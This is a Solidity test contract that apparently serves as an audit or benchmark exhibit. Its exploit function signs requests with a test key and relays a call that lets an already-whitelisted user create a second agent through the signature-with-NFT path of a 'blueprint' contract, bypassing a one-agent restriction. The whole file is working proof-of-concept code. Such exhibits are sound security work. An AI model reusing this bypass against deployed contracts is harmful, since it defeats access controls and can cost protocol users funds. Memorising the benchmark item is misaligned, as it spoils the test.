// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L05_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private signer;

    function _sign(bytes32 projectId, string memory base64Proposal, string memory serverURL)
        private
        view
        returns (bytes memory sig)
    {
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        signer = vm.addr(0xA11CE);
        nft.mint(signer, 1);
        nft.mint(signer, 2);
        blueprint.addWhitelistAddress(signer);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _setup();

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));
        string memory prop1 = "proposal1";
        string memory prop2 = "proposal2";
        string memory url = "app.crestal.network";

        bytes memory sig1 = _sign(pid1, prop1, url);
        blueprint.createAgentWithWhitelistUsersWithSig(pid1, prop1, address(0), url, 1, sig1);
        assertEq(uint256(uint8(blueprint.whitelistUsers(signer))), 2, "first agent not created");

        bytes memory sig2 = _sign(pid2, prop2, url);
        address relayer = address(0xBEEF);
        _attacker(relayer);
        bytes memory data = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid2,
            prop2,
            address(0),
            url,
            sig2,
            2
        );
        vm.prank(relayer);
        bool ok = _bypass("whitelistedUserSecondAgentViaSigWithNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint256(uint8(blueprint.nftTokenIdMap(2))), 2, "second agent not created");
    }
}
